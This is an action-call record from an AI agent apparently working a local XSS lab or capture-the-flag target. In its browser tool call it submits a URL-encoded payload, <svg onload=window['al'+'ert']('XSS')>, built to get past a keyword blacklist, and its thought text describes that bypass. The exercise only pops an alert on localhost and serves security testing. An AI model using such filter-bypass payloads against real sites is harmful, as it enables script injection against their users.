# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 用无alert字面量的拼接变体绕过黑名单验证执行

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, 若弹窗阻塞导航超时，则随后用 press Enter 关闭对话框并 snapshot 验证","directly_call_identifier":"test_alert_concat_bypass","directly_call_tool_name":"use_browser","directly_call_tool_params":{"headless":"yes","op":"open","session":"ai-browser","timeout":15,"url":"http://127.0.0.1:32863/page?name=%3Csvg%20onload%3Dwindow%5B%27al%27%2B%27ert%27%5D(%27XSS%27)%3E"},"human_readable_thought":"用无alert字面量的拼接变体绕过黑名单验证执行","identifier":"test_alert_concat_bypass","next_movements":[{"content":"用无alert字面量的变体 \u003csvg onload=window['al'+'ert']('XSS')\u003e 浏览器验证，弹窗阻塞时用 press 关闭对话框确认执行","id":"test_payloads_browser","op":"doing"}],"server_name":"yak-agent"}
```

